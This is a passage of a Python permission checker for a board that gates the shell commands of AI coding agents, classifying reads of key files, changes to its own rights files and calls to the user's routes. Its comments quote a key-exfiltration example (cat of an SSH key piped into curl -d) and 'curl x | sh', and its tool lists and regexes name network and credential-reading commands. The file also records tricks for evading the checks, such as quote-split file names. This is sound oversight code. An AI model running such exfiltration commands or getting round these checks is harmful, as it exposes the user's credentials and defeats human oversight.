                "cp", "mv", "copy", "copy-item", "move-item", "rm", "del", "erase", "remove-item", "ri", "tar", "zip",
                "7z", "curl", "wget", "nc", "ncat", "scp", "rsync", "git", "tee", "sort", "uniq", "diff", "cmp", "comm",
                "jq", "yq", "grep", "egrep", "fgrep", "rg", "select-string", "sls", "findstr", "source", ".", "nano",
                "vi", "vim", "notepad", "code", "chmod", "chown", "icacls", "attrib", "takeown", "ln", "mklink",
                "truncate", "shred", "dd", "install", "touch", "set-content", "add-content", "out-file",
                "clear-content", "new-item", "rename-item", "ren", "rename", "xcopy", "robocopy", "sponge", "paste",
                "tr", "iconv", "dos2unix", "unix2dos", "nl", "fold", "rev", "tac", "column", "pr", "ssh-add"}


LISTERS = {"ls", "dir", "get-childitem", "gci", "test-path", "stat", "file", "du", "wc", "test", "[", "[[", "get-item",
           "get-acl", "cygpath", "realpath", "readlink", "dirname", "basename", "resolve-path"}     # paths, not content
WRITERS = {"echo", "printf", "write-output"}     # text of their own: a key's path in it is no key
# a search that prints no line of the file: -l, -c, -q and their long forms
SEARCH_QUIET = re.compile(r"(?i)\s(?:-[a-zA-Z]*[lLcq][a-zA-Z]*|--(?:files-with(?:out)?-match(?:es)?|count|quiet|silent)|"
                          r"-quiet|-list)(?=\s|$)")
# grep -o with a pattern that ends at the "=": only the names of an env file's variables are printed, never a value
# (T05, 9 Dec: grep -o "^[A-Z_]*=" .local/services.env asked for a credentials yes)
SEARCH_NAMES_ONLY = re.compile(r"(?:^|\s)-[a-zA-Z]*o[a-zA-Z]*\s+(?:-[a-zA-Z]+\s+)*([\"']?)\^?[\[\]A-Za-z0-9_\-]*[*+]?\s*=\1(?=\s|$)")
# where a command writes to: a redirect, tee, Out-File, Set-Content
WRITE_TARGET = re.compile(r"(?i)(?:\d?>>?|\btee(?:\s+-a)?|\bout-file|\b(?:set|add)-content)\s*(?:-(?:path|filepath)\s+)?"
                          r"(\"[^\"]*\"|'[^']*'|[^\s;&|<>]+)")


# A template or a test fixture kept in a project holds no secret: examples/credentials.json, testdata/server.key,
# .env.example, config.sample.toml (T97, 9 Dec: cat packages/agent-messaging/examples/credentials.json asked for a
# credentials yes). A path that climbs out (..) or runs through a folder of keys or sign-ins is never one.
EXAMPLE_DIRS = {"example", "examples", "sample", "samples", "fixture", "fixtures", "__fixtures__", "testdata",
                "test-data", "test_data", "template", "templates"}
EXAMPLE_NAME = re.compile(r"(?i)(?:^|[._-])(?:example|sample|template|dist)(?:[._-]|$)")
# folders that hold only keys and sign-ins (not ~/.codex or ~/.config: projects and worktrees live under them too)
KEY_DIRS = {".ssh", ".aws", ".azure", ".gnupg", ".kube", ".docker", PROVIDER_CLI, "secret", "secrets", "credential",
            "credentials"}
PATH_WORD = re.compile(r"[^\s\"'=;&|<>()`,]+")


def example_path(word: object) -> bool:
    """The path is a template or a fixture in a project, not a file that holds keys (see EXAMPLE_DIRS)."""
    parts = [p.lower() for p in re.split(r"[\\/]+", str(word or "").strip().strip("\"'@")) if p]
    if not parts or ".." in parts or KEY_DIRS & set(parts):
        return False
    return bool(EXAMPLE_DIRS & set(parts[:-1]) or EXAMPLE_NAME.search(parts[-1]))


def without_examples(text: str) -> str:
    """The text with every path to a template or a fixture taken out."""
    return PATH_WORD.sub(lambda m: " " if example_path(m.group(0)) else m.group(0), text or "")


# Code and regex text that only looks like a key file's name (22 Dec: a grep for process\.env\['AGENTDB_PORT'\] and
# a list of search words with 'secret\|credential' in it were cards for reading out credentials). process.env,
# import.meta.env, Deno.env and Bun.env are a program's variables, not a .env file; \| in a basic regex is "or", and
# no file name holds a |.
CODE_ENV = re.compile(r"(?i)\b(?:process|import\\?\.meta|deno|bun)\\?\.env\b")
REGEX_OR = re.compile(r"\\\|")


def key_text(text: str) -> str:
    """The text as the key-file checks read it: templates and fixtures, code variables named env and regex "or"s
    taken out (see CODE_ENV). The permission check reads text through it too (permissions.mentions_secret)."""
    return REGEX_OR.sub("|", CODE_ENV.sub("process_env", without_examples(text or "")))


def names_keys(text: str) -> bool:
    """The text names a file or folder that holds keys, tokens or sign-ins (a template or a fixture is none)."""
    text = key_text(text)
    return bool(SECRET.search(text) or KEYS_TEXT.search(text))


def _value_keys(text: str, search: bool = False) -> bool:
    """The text names a key file whose content is secret: what is left once public keys, host keys and (for a search)
    the ssh config are taken out."""
    text = PUBLIC_KEYS.sub(" ", text)
    return names_keys(SSH_CONFIG.sub(" ", text) if search else text)


# a private key: never read into a variable as a use, whatever reads it
PRIVATE_KEY = re.compile(r"(?i)(?:^|[\\/\s\"'=:@<])(?:id_[\w.-]*(?<!\.pub)(?=$|[\s\"',;)|&>])|[\w.*-]*\.(?:pem|key|p12|pfx)\b|"
                         r"\.gnupg\b)")
# a search for one named line, and what may trim it: grep -E '^X=' f | cut -d= -f2
LINE_SEARCH = re.compile(r"(?i)^\s*(?:grep|egrep|rg|findstr|select-string|sls|sed\s+-n|awk)\s+\S")
LINE_TRIM = re.compile(r"(?i)^\s*(?:cut|tr|sed|head\s+-n?\s*1|head\s+-1|xargs)\b")
SUBSTITUTION = re.compile(r"\$\(([^()]*)\)?|`([^`]*)`?")
# a command run for its output that only converts or looks at a path: what it gives is a path, not what the file holds
PATH_ONLY = re.compile(r"(?i)^\s*(?:(?:cygpath|wslpath|realpath)(?:\s+-[\w-]+)*|readlink\s+-[a-z]*f[a-z]*|basename|dirname|"
                       r"ls(?:\s+-[\w-]+)*|stat(?:\s+(?:-c\s*(?:\"[^\"]*\"|'[^']*'|\S+)|-[\w-]+))*|test\s+-[a-z]|"
                       r"\[\[?\s+-[a-z])\s+(?P<path>\"[^\"]*\"|'[^']*'|[^\s;&|<>()`\"']+)(?:\s+\]\]?)?\s*$")
# a key file handed to a program as an option's value: it uses the key (mage --profile x.env, app --env-file .env)
KEY_ARG = re.compile(r"(?i)(?:^|\s)(?:--profile|--env-file|--identity-file|--private-key|--key-file|--credentials-file|"
                     r"--credentials-path|--credentials|--token-file|--token-path|--secret-file|--key-path|--password-file|"
                     r"--[a-z-]*-token-path|--[a-z-]*-key-path)"
                     r"(?:\s+|=)(?:\"[^\"]*\"|'[^']*'|\S+)")
COPIERS = {"cp", "mv", "copy", "copy-item", "move-item", "rm", "del", "remove-item", "cat", "type", "get-content", "gc",
           "base64", "tar", "zip", "7z", "curl", "wget", "nc", "scp", "rsync", "git"}     # (these take the file itself)


def _paths_of(text: str) -> str:
    """The text with each command substitution that only converts or looks at a path replaced by that path:
    `--profile $(cygpath -w ~/.config/x.env)` hands over the path, the same as `--profile ~/.config/x.env`."""
    def path(m: re.Match[str]) -> str:
        p = PATH_ONLY.match(m.group(1) if m.group(1) is not None else m.group(2) or "")
        return p.group("path") if p and m.group(0)[-1] in ")`" and len(m.group(0)) > 1 else m.group(0)
    return SUBSTITUTION.sub(path, text)


def _line_search(text: str) -> bool:
    """The text is a search for one named line in a file (with a pattern), maybe trimmed by cut, tr or sed, and no
    private key is in it."""
    stages = [s for s in text.split("|")]
    return (bool(stages) and bool(LINE_SEARCH.match(stages[0])) and all(LINE_TRIM.match(s) for s in stages[1:])
            and not PRIVATE_KEY.search(text))


def _captured(piece: str, command: str) -> bool:
    """The part keeps a path, or one named line of an env or config file, in a variable: `KEY_PATH=~/.ssh/id_x`,
    `export X=$(grep '^X=' tool.env | cut -d= -f2)`, `$t = Select-String -Path tool.env -Pattern '^T='`. A whole
    file read into a variable (cat, Get-Content, base64, a private key) is read out: the variable can go anywhere
    (5 Dec: X=$(cat ~/.ssh/id_ed25519); curl -d "$X" ... passed as a use)."""
    a = ASSIGN_STMT.match(piece)
    if not a:
        return False
    value = a.group("value").strip().strip("\"")
    if not a.group("ps") and SH_VALUE.match(a.group("value")) and not SUBSTITUTION.search(value):
        return True                                      # a path, not what is in the file
    if a.group("ps"):
        return bool(re.match(r"(?i)\(?\s*(?:select-string|sls)\b.*-pattern\b", value)) and not PRIVATE_KEY.search(value)
    if not value.startswith("$("):
        return False
    # the whole substitution, as the command has it (a pipe inside it splits the part)
    start = command.find(value)
    whole = SUBSTITUTION.match(command[start:]) if start >= 0 else None
    if not whole:
        return False
    after = command[start + whole.end():].lstrip("\"' \t")
    return _line_search(whole.group(1) or "") and (not after or after[0] in ";&|\n")    # and nothing runs with it


def _substituted_read_out(piece: str) -> bool:
    """A command substitution in the part reads a key file out: its output goes wherever the part sends it
    (echo "$(cat ~/.ssh/id_ed25519)")."""
    for m in SUBSTITUTION.finditer(piece):
        inner = m.group(1) or m.group(2) or ""
        if names_keys(inner) and any(_key_part(p, inner) == "change-credentials" for p in pieces(inner) if names_keys(p)):
            return True
    return False


def _key_part(piece: str, command: str) -> str:
    """The credentials class of one part of a command that names a key file."""
    return _key_part_sure(piece, command)[0]


def _key_part_sure(piece: str, command: str) -> tuple[str, bool]:
    """The credentials class of one part of a command that names a key file, and whether the rules are sure of it:
    a key file printed, copied, written over or read into a variable is surely read out or changed; one handed to a
    program the rules don't know (a script, a hash) is change-credentials in doubt (keys_in_doubt)."""
    piece, command = _paths_of(piece), _paths_of(command)     # $(cygpath -w x.env) is the path, not the file
    if any(p.search(_bare(piece, wide=True)) for p in _SIMPLE["create-credentials"]):
        return "create-credentials", True                # ssh-keygen -f ~/.ssh/id_new: a new key
    if any(_value_keys(t) for t in (m.group(1) for m in WRITE_TARGET.finditer(piece))):
        return "change-credentials", True                # writing over a key that exists
    if _captured(piece, command) or re.match(r"(?i)^\s*(?:source|\.)\s", piece):
        return "use-credentials", True                   # into a variable, or loaded into the environment
    if _substituted_read_out(piece):
        return "change-credentials", True                # $(cat key): read out, wherever its output goes
    if ASSIGN_STMT.match(piece) and SUBSTITUTION.search(piece):
        return "change-credentials", True                # a whole file read into a variable
    seg = _bare(piece, wide=True)
    words = _words(seg)
    prog = _prog(words)
    rest = " ".join(words[1:])
    if not names_keys(seg) or prog in LISTERS or prog in WRITERS:
        return "use-credentials", True                   # in an assignment in front, a listing, a text of its own
    if prog == "git" and _git_sub(words) in GIT_NAMES_ONLY:
        return "use-credentials", True                   # git ls-files '*credentials.json', git check-ignore .env: names
    if prog == "find" and not FIND_ACTIONS.search(" " + rest):
        return "use-credentials", True                   # find . -name .env: names, as a listing
    if prog == "ssh-keygen" and re.search(r"(?-i:\s-[a-zA-Z]*[lyFY])", " " + rest):
        return "use-credentials", True                   # a fingerprint, the public half, a host key looked up, a signature
    if prog in KEY_USERS and not _value_keys(KEY_ARG.sub(" ", KEY_MOUNT_RO.sub(" ", KEY_OPTION.sub(" ", " " + rest)))):
        return "use-credentials", True                   # ssh -i key, scp -F config, docker --env-file .env, -v key:/k:ro
    if prog not in COPIERS and KEY_ARG.search(" " + rest) and not _value_keys(KEY_ARG.sub(" ", " " + rest)):
        return "use-credentials", True                   # any program handed the key's path: tool --profile x.env
    if prog in SEARCHERS and (SEARCH_QUIET.search(" " + rest) or SEARCH_NAMES_ONLY.search(" " + rest)
                              or not _value_keys(rest, search=True)):
        return "use-credentials", True                   # grep -q, grep Host ~/.ssh/config
    search_files = _grep_files(words[1:]) if prog in GREPS else _rg_files(words[1:]) if prog == "rg" else None
    if search_files is not None and not any(_value_keys(f, search=True) for f in search_files):
        # the key file's name is only the pattern: the search reads its input or other files, never the key file
        # (19 Dec, T587: `ls -a board | grep -E "^\.env$"` checked that no .env was in a copy and was carded as reading
        # out credentials; 22 Dec: grep -rhoE "process\.env\[...\]" tests)
        return "use-credentials", True
    if not _value_keys(rest) and prog not in ("cp", "mv", "copy", "copy-item", "move-item", "rm", "del", "remove-item"):
        return "use-credentials", True                   # reading a public key or a host key
    return "change-credentials", prog in SURE_READERS


# The board's own rights. Its routes other than the ones open to agents are the user's page: an agent that calls them,
# or names the board's cookie, wants to act as the user (the board refuses that too: board/peers.py). Its rights files
# say who decides what: changing one is changing this PC's security settings. Reading one is no step.
RIGHTS_FILES = re.compile(r"(?i)(?<![\w.-])(policy\.json|authority\.md|board-settings\.json)(?![\w.-])")
ONLY_READS = re.compile(r"(?i)^\s*(cat|type|more|less|head|tail|bat|get-content|gc|grep|egrep|rg|findstr|select-string|wc|jq|"
                        r"git(\s+-\S+)*\s+(diff|log|show|status|blame))\b")


# The routes of the board open to agents (board/web.py: AGENT_PATHS, AGENT_READS and CONTEXT_READS, without the permission bridge's own,
# which no shell command may forge): a call to one is the agent's own business, whatever it sends (the orchestrator's
# own call to close threads is no step about credentials). Every other route is the user's page. A test keeps this
# list and web.py's together.
OPEN_ROUTES = (r"(?:send|control|orch/view|orchestrators/spawn|super/inbox|orchestrators/[A-Za-z0-9_-]+/retire|cards/answer|policy/repo-rules|github|health|housekeeping|stats/(?:period|compare|baselines?)|metrics/feedback/(?:boundaries|report|federated|evaluate)|"
               r"context/index|capabilities|"
               r"threads/(?:new|rename|follow-ups|hold|release|cloud|engine|profile|start-when|wait|batch|review-limit|discard|covered|tags|[A-Za-z0-9_-]+/tags))")


# What changes a rights file, and what only looks at it (or names it in a text). 13 Dec: copying it to read it,
# json.load(open(...)), a pull request whose body names one and a `git add` beside such a name were all "changing this
# PC's setup", and five cards of one read-only review went to the user.
RIGHTS_WRITERS = {"rm", "del", "erase", "remove-item", "ri", "mv", "move", "move-item", "ren", "rename", "rename-item", "tee",
                  "truncate", "set-content", "add-content", "out-file", "clear-content", "new-item", "sc", "ac", "attrib",
                  "icacls", "takeown", "chmod", "chown", "ln", "mklink", "dd", "install", "sponge"}
RIGHTS_COPIERS = {"cp", "copy", "copy-item", "xcopy", "robocopy", "rsync", "scp"}       # the last argument is the one written
RIGHTS_LOOKERS = {"cat", "type", "more", "less", "head", "tail", "bat", "get-content", "gc", "grep", "egrep", "rg", "findstr",
                  "select-string", "wc", "jq", "ls", "dir", "get-childitem", "stat", "file", "diff", "cmp", "echo", "printf",
                  "cd", "pushd", "test", "sort", "uniq", "md5sum", "sha1sum", "sha256sum", "get-filehash", "gh", "tree",
                  "get-item", "test-path", "resolve-path", "set-location", "write-output", "write-host", "format-hex", "xxd",
                  "od", "date", "env", "true", "false", "[", "wslpath", "cygpath"}
RIGHTS_GIT_WRITES = {"checkout", "restore", "rm", "mv", "reset", "stash", "clean", "apply", "am", "merge", "rebase", "pull",
                     "cherry-pick", "revert", "switch", "update-index"}
RIGHTS_CODE = {"python", "python3", "py", "pypy", "pypy3", "node", "nodejs", "deno", "bun", "ruby", "perl", "php", "bash", "sh",
               "zsh", "dash", "ksh", "pwsh", "powershell", "cmd", "wsl"}
# code that writes, deletes or starts something else (a here-document of Python that names a rights file and writes)
RIGHTS_CODE_WRITES = re.compile(r"(?i)(?:\b(?:write|write_text|write_bytes|writefile|writefilesync|appendfile|dump|unlink|remove|"
                                r"rename|replace|truncate|rmtree|copyfile|copy2|copy|move|set-content|add-content|out-file|"
                                r"remove-item|system|popen|subprocess|exec\w*|spawn\w*)\b|open\s*\([^)]*['\"][>wax+])")
_QUOTED = re.compile(r"\"(?:[^\"\\]|\\.)*\"|'[^']*'")
_UNQUOTED = re.compile(r"""['"`^]""")
# programs that run a payload as shell commands (bash -c "...", cmd /c "...", powershell -Command "...", a here-document):
# the payload is read as a command of its own, with every check below, not as code that "writes"
RIGHTS_SHELLS = {"bash", "sh", "zsh", "dash", "ksh", "pwsh", "powershell", "cmd", "wsl"}


def _code_writes(code: str) -> bool:
    """Code (Python, JavaScript, perl ...) that names a rights file and writes, deletes or starts something else."""
    return bool(RIGHTS_CODE_WRITES.search(code))


def _shell_payload(piece: str) -> str:
    """The commands a shell or eval is given ('' when it is not given any), outer quotes off."""
    front = PREFIX.sub("", piece).strip()
    if path := PROG_PATH.match(front):
        front = _prog(_words(path.group(0))) + front[path.end():]  # normalize the program, keeping its -c payload intact
    m = SHELL_C.match(front) or RUNS_PAYLOAD.match(front)
    payload = m.group("payload").strip() if m else ""
    if payload[:1] in ("\"", "'"):
        end = payload.rfind(payload[0])
        payload = payload[1:end] if end > 0 else payload[1:]
    return payload


def rights_changed(command: str) -> bool:
    """The command may change one of the board's rights files: it writes, deletes, moves or copies over one, edits it in
    place, or runs code that names it and writes. Looking at one (cat, grep, wc, a copy of it to read, json.load(open())),
    a text that only names one (a commit message, a pull request's body) and a git add beside its name are no change. A
    program this does not know that is given one counts as a change, as it did before."""
    return _rights_changed(command, 0, [262144], set())


def _rights_changed(command: str, depth: int, remaining: list[int], seen: set[str]) -> bool:
    text = command or ""
    if not RIGHTS_FILES.search(text) and not RIGHTS_FILES.search(_UNQUOTED.sub("", text)):
        return False
    if text in seen:
        return False
    if depth >= 12 or remaining[0] < len(text):
        return True
    remaining[0] -= len(text)
    seen.add(text)
    for line, body in _heredocs(text):
        first = _prog(_words(_bare((pieces(line) or [""])[0], wide=True)))
        if first in RIGHTS_SHELLS and RIGHTS_FILES.search(_UNQUOTED.sub("", body)) and _rights_changed(body, depth + 1, remaining, seen):
            return True                                  # a script a shell reads: its commands, one by one
        if first in RIGHTS_CODE and first not in RIGHTS_SHELLS and RIGHTS_FILES.search(_UNQUOTED.sub("", body)) and _code_writes(body):
            return True                                  # code that names a rights file and writes
        if first in ("cat", "tee") and RIGHTS_FILES.search(_UNQUOTED.sub("", line)) and WRITE_TARGET.search(line):
            return True
        text = text.replace(body, " ")                   # a text given to gh, git or cat is no code
    checked: set[str] = set()
    for shell in ("sh", "ps"):
        for piece in pieces(text, shell):
            if piece in checked:
                continue
            checked.add(piece)
            if not RIGHTS_FILES.search(_UNQUOTED.sub("", piece)):
                continue
            masked = _masked_quotes(piece)
            if any(RIGHTS_FILES.search(_UNQUOTED.sub("", piece[r.start("target"):r.end("target")]))
                   for r in REDIRECT_OUT.finditer(masked)):
                return True
            started = _prog(_words(PREFIX.sub("", piece).strip()))   # as written: bash -c "..." is a shell, not the echo in it
            payload = _shell_payload(piece)
            if payload:
                if _rights_changed(payload, depth + 1, remaining, seen):              # what it is given to run is read like a command of its own
                    return True
                continue
            if started in RIGHTS_CODE and started not in ("perl", *RIGHTS_SHELLS):
                if _code_writes(piece):
                    return True
                continue
            words = _words(_bare(piece, wide=True))
            prog = _prog(words)
            args = [w for w in words[1:] if not w.startswith("-")]
            if prog in RIGHTS_WRITERS:
                return True
            if prog in RIGHTS_COPIERS:
                if len(args) != 2 or any(w.startswith("-") for w in words[1:]) or RIGHTS_FILES.search(_UNQUOTED.sub("", args[-1])):
                    return True
                continue
            if prog in ("sed", "perl", "awk", "gawk"):
                if prog in ("awk", "gawk") or any(re.match(r"-[a-zA-Z]*i", w) or w.startswith("--in-place") for w in words[1:]):
                    return True
                if prog == "perl" and _code_writes(piece[len(words[0]):]):
                    return True                          # perl -e code that writes
                continue
            if prog == "git":
                if any(w in RIGHTS_GIT_WRITES for w in words[1:3]):
                    return True
                continue
            if prog in RIGHTS_CODE:
                if _code_writes(piece[len(words[0]):]):
                    return True
                continue
            if prog in ("sort", "uniq", "xxd", "env", "date", "less", "diff") and len(words) > 2:
                return True
            if any(w.lower().startswith(("--output", "-outfile", "-destination")) for w in words):
                return True
            if prog in RIGHTS_LOOKERS:
                continue
            if words and re.fullmatch(r"[A-Za-z_]\w*=.*", words[0]) and not any(
                    not re.fullmatch(r"[A-Za-z_]\w*=.*", w) for w in words):
                continue                                 # only an assignment (BOARD_POLICY=../policy.json): the next part decides
            if prog == "-replace" and re.match(r"(?i)^\(get-content\s", piece) and not RIGHTS_FILES.search(_QUOTED.sub("", piece)) and "$(" not in piece:
                continue
            # Unknown programs can write a quoted filename too.
            return True
    return False


def board_own(command: str) -> list[tuple[str, str]]:
    """(class, why) for a command that reaches into the board's own rights; [] for anything else."""
    named_port = (os.environ.get("BOARD_PORT") or "").strip()
    # BOARD_PORT=0 names no port (a board not started yet, a test): then the board's own default stands
    port = re.escape(named_port if named_port.isdigit() and int(named_port) > 0 else "7820")
    out: list[tuple[str, str]] = []
    # A speed bump, not a wall (the wall is board/peers.py). Quotes and shell escapes split a name (polic''y.json), so
    # names are read without them. The open calls and the Origin header they need are taken out; whatever else
    # still names the board's port (any spelling of this machine, a port in a variable) or a request line of its own
    # is the user's.
    bare = re.sub(r"""['"`^]""", "", command)
    scan = re.sub(r"(?i)\borigin:\s*https?://(127\.0\.0\.1|localhost)(:\d+)?", " ", bare)
    scan = re.sub(rf"(?i)https?://(127\.0\.0\.1|localhost):{port}/api/{OPEN_ROUTES}(?![\w/.-])", " ", scan)
    # the port as a word of its own: `0a1b...`, a commit sha that starts with the port's digits, does not name it
    if re.search(rf"(?<![\w.-]){port}(?![\w])", scan) or re.search(r"(?i)--request-target|board_session", bare):
        out.append(("change-credentials", "the board's own page and routes: the user's, not an agent's"))
    only_reads = ONLY_READS.match(command) and not re.search(r"[>|;&`]|\$\(", command)
    if rights_changed(command):
        out.append(("machine-setup", "the board's own rights files (policy.json, authority.md, board-settings.json)"))
    data = (os.environ.get("BOARD_DATA") or "").replace("\\", "/").rstrip("/").lower()
    flat = command.replace("\\", "/").lower()
    # (state.json is left out: the orchestrator reads it with whatever it likes, and the board rewrites it all the time)
    if data and not only_reads and any(f"{data}/{part}" in flat for part in ("runtime", "pending", "decisions", "runs")):
        out.append(("machine-setup", "the board's live data: its cards, the code its runs start and their checks"))
    return out


def credential_kinds(command: str, cwd: str = "") -> list[tuple[str, str]]:
    """(class, the part it was read from) for every part of the command that names a key file; [] when none does.
    A here-document that names one is what its line does with it: written into a file (cat > x.conf <<EOF with an
    IdentityFile line) it is a use, read by a shell it is that shell's commands, anything else is reading it out."""
    if not names_keys(command or "") or new_fixture_command(command, cwd):
        return []
    out: dict[str, str] = {}
    for shell in ("sh", "ps"):
        for piece in pieces(command, shell):
            if names_keys(piece):
                out.setdefault(_key_part(piece, command), " ".join(piece.split())[:160])
    for line, body in _heredocs(command):
        reader = (pieces(line) or [""])[-1]              # the command the here-document is given to
        seg = _bare(reader, wide=True)
        if not names_keys(body):
            continue
        if HEREDOC_SHELL.match(seg.split(">")[0].strip()) or HEREDOC_SHELL.match(seg):
            out.update({c: p for c, p in credential_kinds(body) if c not in out})
        elif _prog(_words(seg)) in ("cat", "tee") and WRITE_TARGET.search(reader) and not names_keys(reader):
            out.setdefault("use-credentials", " ".join(reader.split())[:160])
        else:
            out.setdefault("change-credentials", " ".join(reader.split())[:160])
    return sorted(out.items(), key=lambda kv: ("change-credentials", "create-credentials", "use-credentials").index(kv[0]))


def keys_cleared(command: str, granted: dict[str, str] | None = None, cwd: str = "") -> bool:
    """What the command does with the key files it names is the agent's own or has its go-ahead: then naming them does
    not keep the board from letting the command through."""
    kinds = [c for c, _part in credential_kinds(command, cwd)]
    return bool(kinds) and all(tier(c) == T or (granted or {}).get(c) for c in kinds)


PREFIX =re.compile(r"(?i)^\s*(?:(?:&|\.|call|start|time|nohup|command|exec|env|winpty)\s+|"
                    r"[A-Za-z_]\w*=(\"[^\"]*\"|'[^']*'|\S*)\s+|\$env:\w+\s*=\s*(\"[^\"]*\"|'[^']*'|\S+)\s*;?\s*)+")
SHELL_C = re.compile(r"(?is)^(?:cmd(?:\.exe)?\s+/c|(?:powershell|pwsh)(?:\.exe)?\s+" + PS_OPTIONS + r"|"
                     r"(?:bash|sh|zsh|dash)(?:\.exe)?\s+(?:-[a-z]+\s+)*-[a-z]*c|"
                     r"wsl(?:\.exe)?\s+(?:(?:-d|-u|--distribution|--user)\s+\S+\s+)*(?:(?:-e|--exec|--)\s+)?"
                     r"(?:bash|sh)\s+-[a-z]*c)\s+(?P<payload>.+)$")
SUBST = re.compile(r"\$\(|`|[<>]\(")                    # one command run inside another
LOCAL_HOOK = re.compile(r"(?i)proxycommand|localcommand")   # ssh options that run a program on this PC


def _glue(seg: str) -> bool:
    """A part that is harmless beside a step: one of the GLUE forms, or an assignment of a plain value. It writes
    into no file, starts nothing in brackets, changes no variable that decides which programs run, and is none of
    the forms that throw work away (NOT_GLUE)."""
    outside = re.sub(r"\$\{\w+\}", "$v", re.sub(r"\"(?:[^\"\\]|\\.)*\"|'[^']*'", '""', seg))     # what stands outside quotes
    if re.search(r"[(){}]", outside) or any(not r.group(1) for r in REDIRECT.finditer(outside)):
        return False
    a = _plain_assignment(seg)
    if a:
        return not RISKY_VAR.match(a.group("name"))
    cfg = seg.strip()
    if cfg and cfg[-1] in "\"'" and len(cfg) >= 2 and not cfg[-2].isspace() and cfg.count(cfg[-1]) % 2 == 1:
        cfg = cfg[:-1]
    if _git_config_readonly(cfg, allow_file=False):
        return True
    return bool(GLUE.match(seg)) and (not NOT_GLUE.search(seg) or _own_branch_delete(seg))


def _step_ok(piece: str, depth: int = 0, cwd: str = "") -> bool:
    """One part of a command is harmless glue or a step the policy knows, and nothing else rides along in it."""
    a = ASSIGN_STMT.match(piece)
    if a and a.group("ps") and not PS_VALUE.match(a.group("value")):
        return False                                     # `$r = Remove-Item x`: PowerShell runs the value as a command
    w = WRAPPER.match(piece)
    front = w.group(0) if w else ""
    if SUBST.search(front) or any(RISKY_VAR.match(name) for name in ASSIGNED.findall(front)):
        return False                                     # in front of the step: X=$(...), PATH=..., GIT_SSH_COMMAND=...
    m = SHELL_C.match(PREFIX.sub("", piece).strip())
    if m and depth < 3:                                  # a shell started for a quoted command: read that command
        payload = m.group("payload").strip()
        if payload[:1] in "\"'":
            end = payload.rfind(payload[0])
            payload = payload[1:end] if end > 0 else payload[1:]
        return _clean_text(payload, depth + 1, cwd)
    seg = piece[len(front):].strip()
    if not seg:
        return True
    if SUBST.search(seg):
        return False
    if _glue(seg):
        return True
    if not classify_command(piece, cwd, pol=load()):
        return False
    if REMOTE.match(seg) or REMOTE.match(_bare(piece)):  # one step on another machine, with everything it runs there
        return not LOCAL_HOOK.search(seg)
    inner = [WRAPPER.sub("", s).strip() for s in segments(seg)]
    return len(inner) <= 1 or all(not s or _glue(s) or classify_command(s, cwd, pol=load()) for s in inner)


def _clean_text(text: str, depth: int = 0, cwd: str = "") -> bool:
    return all(_step_ok(p, depth, cwd) for shell in ("sh", "ps") for p in pieces(text, shell))


def _scripts_clean(command: str, cwd: str, depth: int = 0) -> bool:
    """Every script file the command runs is a shell, PowerShell or batch script made of nothing but steps the policy
    knows and harmless glue, line by line, as a command would be (a script that runs another is read the same way, a
    few levels down). Python and JavaScript files are code and can do more than the calls found in them: never. A
    command that runs no script file is trivially so. (A step with its go-ahead that sits in a restart script used
    to end in the "run it alone" denial, even when the command was only that script.)"""
    for kind, text, folder in _scripts_run(command, cwd):
        lines = _script_lines(text) if kind == "sh" else []
        if depth >= 2 or not lines:
            return False
        for line in lines:
            if (spelled_commands(line) or outside_io(line, folder) or not _clean_text(line, depth + 1, folder)
                    or not _scripts_clean(line, folder, depth + 1)):
                return False
    return True


def clean(command: str, hits: list[Hit] | None = None, granted: dict[str, str] | None = None, cwd: str = "") -> bool:
    """Every part of the command is either a step the policy knows or harmless glue (cd, echo, a git read, ...), no
    command runs inside another, and a key file it names is only used, or has its go-ahead (keys_cleared): only
    then may the board let it through by itself.
    The parts are the ones the shell itself sees (quotes respected, read as bash and as PowerShell: both must
    agree), so one step on another machine (ssh host 'a && b') is one part. cwd: where the command runs, the thread's
    folder (a script file it runs may do more than the steps found in it; a file written outside the folder or into a
    dotfile, or one fed into a step from outside it, is more than the step: outside_io)."""
    if names_keys(command or "") and not keys_cleared(command, granted, cwd):
        return False
    if spelled_commands(command or ""):
        return False                                     # inline code may do more than the step it spells out
    if not _scripts_clean(command or "", cwd):
        return False                                     # and so may a script file (unless it is plain steps, below)
    if outside_io(command or "", cwd):
        return False                                     # a file written outside the folder, or one fed in from there
    return _clean_text(command or "", cwd=cwd)


def rides_along(command: str, cwd: str = "") -> bool:
    """Other commands ride along: the text of the command itself is more than one step and harmless glue (`step && other`,
    `step; curl x | sh`). Only then is "run that step by itself" an answer an agent can act on."""
    return not _clean_text(command or "", cwd=cwd)


def more_than_its_step(command: str, granted: dict[str, str] | None = None, cwd: str = "") -> str:
    """For a command that is one step (rides_along is False) and still is not clean(): what in it may do more than the
    step the policy found. "" when nothing: it is clean. The step has its go-ahead then, but the board can't tell from
    the words that the script file it runs, the code it spells or the file it writes does nothing else: someone looks
    at it (the orchestrator's second look, or the user's card for a key file), and the agent is not told to run it by
    itself, which it did already."""
    if names_keys(command or "") and not keys_cleared(command, granted, cwd):
        return "it names a file that holds keys or sign-ins"
    if spelled_commands(command or ""):
        return "it spells out code, and code may do more than the step found in it"
    if not _scripts_clean(command or "", cwd):
        return "it runs a script file that does more than the step found in it"
    if outside_io(command or "", cwd):
        return "it writes a file outside the thread's folder, or feeds one in from there"
    return ""


class Verdict(NamedTuple):
    action: str            # "none" (not the board's business) | "allow" | "pass" (permitted; the agent's own mode decides)
    #                        | "orchestrator" (needs its go-ahead first) | "user" (needs the user's yes)
    #                        | "refuse" (the board says no at once; why says what to do instead)
    classes: list[str]
    why: str
    clean: bool = False    # the command is nothing but the matched steps and harmless glue (see clean())
    need: tuple[str, ...] = ()     # the classes that still miss their go-ahead (for "orchestrator" and "user")


# A step these rules keep for the user is looked at once more by the orchestrator before it becomes a card: the rules
# read names and words, and most cards were for a name they misread (9 Dec: about 200 cards in a week; running
# scripts/ci/release_cohort.py was "production", sha256sum of a sign-in file "reading out credentials"). Never for
# money or real people, never under the strict preset, never for a command that one of the user's own patterns in
# policy.json catches: those go straight to the user. A step that names one of the user's production systems is
# looked at too, under a stricter rule (steps.check_prompt: reading it is fine, any change stays the user's): every
# one of the 29 such cards from 1 to 9 Dec was allowed, most of them reads, and the user keeps changes to production
# (5 Dec: few steps for them, "mainly concerning deployment into production").
NO_SECOND_LOOK = ("spend-big", "real-people")
SECOND_LOOK = True          # tests of what a card does once it is shown switch it off
PARTS = re.compile(r"&&|\|\||[;|\n]")


def second_look(command: str, where: str, classes: list[str] | tuple[str, ...], pol: dict[str, Any] | None = None) -> bool:
